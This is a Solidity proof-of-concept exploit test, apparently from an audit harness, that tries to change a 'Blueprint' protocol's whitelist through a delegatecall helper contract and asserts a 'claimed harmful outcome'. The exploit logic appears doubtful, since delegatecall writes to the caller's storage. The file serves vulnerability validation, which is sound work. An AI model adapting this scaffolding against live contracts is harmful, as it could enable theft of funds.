// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract DelegateAttacker_256_L02_r1 {
    function exec(address target, bytes calldata data) external returns (bool ok) {
        (ok,) = target.delegatecall(data);
    }
}

contract Exploit_256_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        DelegateAttacker_256_L02_r1 attacker = new DelegateAttacker_256_L02_r1();

        address[] memory list = new address[](1);
        list[0] = address(attacker);
        bytes memory setWl = abi.encodeCall(Blueprint.setWhitelistAddresses, (list));
        attacker.exec(address(blueprint), setWl);

        bytes memory topUp = abi.encodeCall(BlueprintCore.userTopUp, (address(mockToken), 1));
        attacker.exec(address(blueprint), topUp);

        // Claimed harmful outcome: attacker mutated the live protocol's whitelist.
        assertTrue(
            blueprint.isWhitelistUser(address(attacker)),
            "delegatecall did not mutate live protocol storage"
        );
    }
}
